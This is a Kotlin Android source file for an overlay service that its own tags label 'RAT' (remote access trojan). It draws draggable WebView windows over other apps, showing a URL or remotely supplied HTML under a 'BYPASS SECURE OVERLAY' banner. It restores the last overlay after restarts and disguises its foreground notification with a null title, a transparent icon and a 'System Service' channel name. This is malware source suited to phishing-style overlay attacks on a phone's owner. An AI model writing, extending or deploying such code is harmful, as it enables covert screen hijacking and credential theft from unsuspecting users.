package com.app.bypass.pro.services

import com.app.bypass.pro.R
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.PixelFormat
import android.os.Build
import android.os.IBinder
import android.util.Base64
import android.util.Log
import android.graphics.BitmapFactory
import java.io.ByteArrayOutputStream
import android.util.TypedValue
import android.view.Gravity
import android.view.WindowManager
import android.view.MotionEvent
import android.view.View
import android.webkit.WebSettings
import android.webkit.WebView
import android.webkit.WebViewClient
import androidx.core.app.NotificationCompat
import kotlin.math.abs

private const val TAG = "RAT_DEBUG"

class OverlayWebViewService : Service() {

    private var windowManager: WindowManager? = null
    private val webViews = mutableListOf<WebView>()

    companion object {
        var instance: OverlayWebViewService? = null
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Log.d(TAG, "[OverlayWV] onCreate")
        instance = this
        windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
        // Check overlay permission early
        if (!android.provider.Settings.canDrawOverlays(this)) {
            Log.e(TAG, "[OverlayWV] NO OVERLAY PERMISSION — service will not show WebView")
        }
        createNotificationChannel()
        if (Build.VERSION.SDK_INT >= 34) { // Build.VERSION_CODES.UPSIDE_DOWN_CAKE
            try {
                startForeground(3001, createNotification(), android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
            } catch (e: Exception) {
                Log.e(TAG, "[OverlayWV] Error startForeground API 34+: ${e.message}", e)
                startForeground(3001, createNotification())
            }
        } else {
            startForeground(3001, createNotification())
        }    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val action = intent?.action ?: "RESTORE"
        Log.d(TAG, "[OverlayWV] onStartCommand action=$action")

        when (action) {
            "CLEAR"    -> { 
                clearAll()
                prefs.edit().remove("LAST_WV_URL").remove("LAST_WV_HTML").apply()
                Log.d(TAG, "[OverlayWV] CLEAR all WebViews") 
            }
            "ADD"      -> {
                val url = intent?.getStringExtra("URL") ?: "https://google.com"
                Log.d(TAG, "[OverlayWV] ADD url=$url")
                prefs.edit().putString("LAST_WV_URL", url).remove("LAST_WV_HTML").apply()
                addWebView(url = url)
            }
            "ADD_HTML" -> {
                val html = intent?.getStringExtra("HTML") ?: "<h1>Hello</h1>"
                Log.d(TAG, "[OverlayWV] ADD_HTML len=${html.length}")
                prefs.edit().putString("LAST_WV_HTML", html).remove("LAST_WV_URL").apply()
                addWebView(html = html)
            }
            "RESTORE" -> {
                if (webViews.isEmpty()) {
                    val lastUrl = prefs.getString("LAST_WV_URL", null)
                    val lastHtml = prefs.getString("LAST_WV_HTML", null)
                    when {
                        lastHtml != null -> addWebView(html = lastHtml)
                        lastUrl != null -> addWebView(url = lastUrl)
                    }
                }
            }
        }
        return START_STICKY
    }

    /**
     * Adds a WebView overlay.
     * @param url  Load a URL (if html is null)
     * @param html Render raw HTML content directly (takes priority over url)
     */
    private fun addWebView(url: String? = null, html: String? = null) {
        if (!android.provider.Settings.canDrawOverlays(this)) {
            Log.e(TAG, "[OverlayWV] Cannot add WebView: no SYSTEM_ALERT_WINDOW permission")
            return
        }
        try {
            val wv = WebView(this)
            // CRITICAL: hardware acceleration required for WebView to render in overlay on Infinix/XOS
            wv.setLayerType(View.LAYER_TYPE_HARDWARE, null)
            wv.settings.apply {
                javaScriptEnabled     = true
                domStorageEnabled     = true
                loadWithOverviewMode  = true
                useWideViewPort       = true
                cacheMode             = WebSettings.LOAD_DEFAULT
                allowFileAccess       = true
                mixedContentMode      = WebSettings.MIXED_CONTENT_ALWAYS_ALLOW
            }
            wv.setBackgroundColor(android.graphics.Color.TRANSPARENT)
            wv.webViewClient = object : WebViewClient() {
                override fun onPageFinished(view: WebView?, url: String?) {
                    Log.d(TAG, "[OverlayWV] WebView page loaded: $url")
                }
                override fun onReceivedError(view: WebView?, errorCode: Int, description: String?, failingUrl: String?) {
                    Log.e(TAG, "[OverlayWV] WebView error $errorCode: $description for $failingUrl")
                }
            }

            val dm = resources.displayMetrics
            val screenW = dm.widthPixels
            val screenH = dm.heightPixels

            // 16:9 overlay — take 60% of screen width, height = width * 9/16
            val w = (screenW * 0.70f).toInt() // Slightly larger (70%) for better visibility
            val h = (w * 9f / 16f).toInt()

            val index   = webViews.size
            val xOffset = (screenW - w) / 2 // Center by default
            val yOffset = 100 + (index % 5) * 30

            val params = WindowManager.LayoutParams(
                w,
                h,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_PHONE,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL or
                        WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                        WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED or
                        WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
                PixelFormat.TRANSLUCENT
            )
            params.gravity = Gravity.TOP or Gravity.START
            params.x = xOffset
            params.y = yOffset

            if (html != null) {
                // Keep server HTML intact while adding viewport and Bypass branding.
                val logoSource = logoDataUri()
                val logo = if (logoSource.isEmpty()) "" else "<img class='bypass-logo' src='$logoSource' alt='Bypass'>"
                val viewport = if (!html.contains("viewport")) {
                    "<meta name='viewport' content='width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no'>"
                } else ""
                val styledHtml = """
                    <!doctype html><html><head>$viewport<style>
                    html,body{margin:0;padding:0;background:#050B18;color:#EAF4FF;font-family:Arial,sans-serif;}
                    .bypass-shell{min-height:100vh;box-sizing:border-box;background:#0B1630;border:1px solid #176BCE;border-radius:10px;overflow:hidden;}
                    .bypass-header{display:flex;align-items:center;gap:10px;padding:12px 16px;background:linear-gradient(135deg,#1683FF,#35C9FF);color:#050B18;}
                    .bypass-logo{width:30px;height:30px;object-fit:contain;}
                    .bypass-title{font-size:18px;font-weight:700;letter-spacing:2px;}.bypass-subtitle{font-size:10px;letter-spacing:1px;opacity:.8;}
                    .bypass-content{padding:12px;box-sizing:border-box;}
                    </style></head><body><div class='bypass-shell'><header class='bypass-header'>$logo<div><div class='bypass-title'>BYPASS</div><div class='bypass-subtitle'>SECURE OVERLAY</div></div></header><main class='bypass-content'>$html</main></div></body></html>
                """.trimIndent()

                wv.loadDataWithBaseURL(
                    "https://local.overlay/",
                    styledHtml,
                    "text/html",
                    "UTF-8",
                    null
                )
            } else {
                wv.loadUrl(url ?: "https://google.com")
            }

            // Add Dragging capability
            wv.setOnTouchListener(object : View.OnTouchListener {
                private var initialX = 0
                private var initialY = 0
                private var initialTouchX = 0f
                private var initialTouchY = 0f
                private var isDragging = false

                override fun onTouch(v: View, event: MotionEvent): Boolean {
                    when (event.action) {
                        MotionEvent.ACTION_DOWN -> {
                            initialX = params.x
                            initialY = params.y
                            initialTouchX = event.rawX
                            initialTouchY = event.rawY
                            isDragging = false
                            return false // allow WebView to process clicks
                        }
                        MotionEvent.ACTION_MOVE -> {
                            val dx = (event.rawX - initialTouchX).toInt()
                            val dy = (event.rawY - initialTouchY).toInt()
                            if (abs(dx) > 10 || abs(dy) > 10) {
                                isDragging = true
                                params.x = initialX + dx
                                params.y = initialY + dy
                                windowManager?.updateViewLayout(wv, params)
                                return true // consume event, prevent scrolling while dragging
                            }
                        }
                        MotionEvent.ACTION_UP -> {
                            if (isDragging) return true
                        }
                    }
                    return false
                }
            })

            windowManager?.addView(wv, params)
            webViews.add(wv)
            Log.d(TAG, "[OverlayWV] WebView added — total overlays: ${webViews.size}")
        } catch (e: Exception) {
            Log.e(TAG, "[OverlayWV] addWebView FAILED: ${e.message}")
        }
    }

    private fun logoDataUri(): String {
        return try {
            val bitmap = BitmapFactory.decodeResource(resources, R.drawable.logo_bypass) ?: return ""
            val output = ByteArrayOutputStream()
            if (!bitmap.compress(android.graphics.Bitmap.CompressFormat.PNG, 100, output)) return ""
            "data:image/png;base64," + Base64.encodeToString(output.toByteArray(), Base64.NO_WRAP)
        } catch (e: Exception) {
            Log.w(TAG, "[OverlayWV] logo load failed", e)
            ""
        }
    }

    private fun clearAll() {
        for (wv in webViews) {
            try { windowManager?.removeView(wv) } catch (e: Exception) {}
        }
        webViews.clear()
    }

    override fun onDestroy() {
        clearAll()
        instance = null
        super.onDestroy()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel("OverlayWV", "System Service", NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            (getSystemService(NotificationManager::class.java))?.createNotificationChannel(ch)
        }
    }

    private fun createNotification(): Notification {
        return NotificationCompat.Builder(this, "OverlayWV")
            .setContentTitle(null).setContentText(null)
            .setSmallIcon(R.drawable.icon_transparent)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }
}
